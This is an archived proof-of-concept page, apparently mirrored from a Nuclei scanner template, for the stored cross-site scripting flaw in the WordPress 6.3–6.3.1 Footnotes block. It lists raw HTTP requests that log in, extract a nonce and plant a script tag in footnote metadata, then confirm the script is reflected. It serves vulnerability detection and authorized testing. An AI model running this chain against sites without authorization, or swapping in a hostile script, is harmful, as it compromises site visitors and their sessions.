---
title: 'wp-footnote-xss: WordPress 6.3-6.3.1 Footnotes Block - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-footnote-xss.yaml
biupoc_url: https://poc.biu.life/ti/ZbCP7OBRz9ZRKMxhtYfTrZM5A-sW8UXn_w_yxJ3z6hTrujKskqF966XJMIbfJUU9lsy2W1r2QooYwhWsfB9rITOYQA_2SRxISlzNld3DAuznZgGaCaaigWX5XTE
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-63-631-authenticatedcontributor-cross-site-scripting-via-footnotes-block?asset_slug=wordpress
- https://wpscan.com/vulnerability/63270b61-dddd-4cc0-a091-a04cb4f682ec/
- https://patchstack.com/database/vulnerability/wordpress/wordpress-core-6-3-2-auth-contributor-cross-site-scripting-via-footnotes-block
- https://www.wordfence.com/blog/2023/10/wordpress-6-3-2-security-release-what-you-need-to-know/
- https://patchstack.com/articles/wordpress-core-6-3-2-security-update-technical-advisory/
- https://www.searchenginejournal.com/wordpress-6-3-2-security-update-for-8-vulnerabilities/498398/
- https://www.tenable.com/plugins/was/114088
---

# wp-footnote-xss: WordPress 6.3-6.3.1 Footnotes Block - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZbCP7OBRz9ZRKMxhtYfTrZM5A-sW8UXn_w_yxJ3z6hTrujKskqF966XJMIbfJUU9lsy2W1r2QooYwhWsfB9rITOYQA_2SRxISlzNld3DAuznZgGaCaaigWX5XTE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress does not escape some of its Footnotes block options before outputting them back in a page/post where the block is embed.

## PoC

```yaml
id: wp-footnote-xss

info:
  name: WordPress 6.3-6.3.1 Footnotes Block - Cross-Site Scripting
  author: nqdung2002
  severity: medium
  description: |
    WordPress does not escape some of its Footnotes block options before outputting them back in a page/post where the block is embed.
  impact: |
    This could allow users with the contributor role and above to perform Stored Cross-Site Scripting attacks.
  reference:
    - https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-63-631-authenticatedcontributor-cross-site-scripting-via-footnotes-block?asset_slug=wordpress
    - https://wpscan.com/vulnerability/63270b61-dddd-4cc0-a091-a04cb4f682ec/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 6.4
    cwe-id: CWE-79
  metadata:
    max-request: 4
    framework: wordpress
  tags: wpscan,xss,wp,wordpress,footnote,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1

      - |
        GET /wp-admin/post-new.php HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /?rest_route=/wp/v2/posts/{{postid}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        X-HTTP-Method-Override: PUT
        X-WP-Nonce: {{nonce}}

        {
          "id": {{postid}},
          "title": "Stored XSS via Footnote Block",
          "content": "<!-- wp:paragraph -->\n<p>Test CVE<sup data-fn=\"testid\" class=\"fn\"><a href=\"#testid\" id=\"testid-link\">1</a></sup></p>\n<!-- /wp:paragraph -->\n\n<!-- wp:footnotes /-->",
          "meta": {
            "footnotes": "[{\"content\":\"<script>alert(document.domain)</script>\",\"id\":\"testid\"}]"
          },
          "status": "pending"
        }

      - |
        GET /?p={{postid}} HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code_4 == 200'
          - 'contains(body_4, "<script>alert(document.domain)</script>")'
          - 'contains(header_4, "text/html")'
        condition: and

    extractors:
      - type: regex
        name: postid
        part: body_2
        group: 1
        regex:
          - 'post=(\d+)'
        internal: true

      - type: regex
        name: nonce
        part: body_2
        group: 1
        regex:
          - 'createNonceMiddleware\(\s"(.*)\"\s\)'
        internal: true
# digest: 490a00463044022034a36e31bb404688b1b5eb8b4bb9ade8b28634584acf94b13e5bd6540ee803ae0220051b5fb8b1163a3b1136a5d907a46abb5eba1427eb641c7488ce3a667832600a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-footnote-xss-wordpress-6-3-6-3-1-footnotes-block-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-footnote-xss-wordpress-6-3-6-3-1-footnotes-block-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-footnote-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-63-631-authenticatedcontributor-cross-site-scripting-via-footnotes-block?asset_slug=wordpress
- https://wpscan.com/vulnerability/63270b61-dddd-4cc0-a091-a04cb4f682ec/
- https://patchstack.com/database/vulnerability/wordpress/wordpress-core-6-3-2-auth-contributor-cross-site-scripting-via-footnotes-block
- https://www.wordfence.com/blog/2023/10/wordpress-6-3-2-security-release-what-you-need-to-know/
- https://patchstack.com/articles/wordpress-core-6-3-2-security-update-technical-advisory/
- https://www.searchenginejournal.com/wordpress-6-3-2-security-update-for-8-vulnerabilities/498398/
- https://www.tenable.com/plugins/was/114088
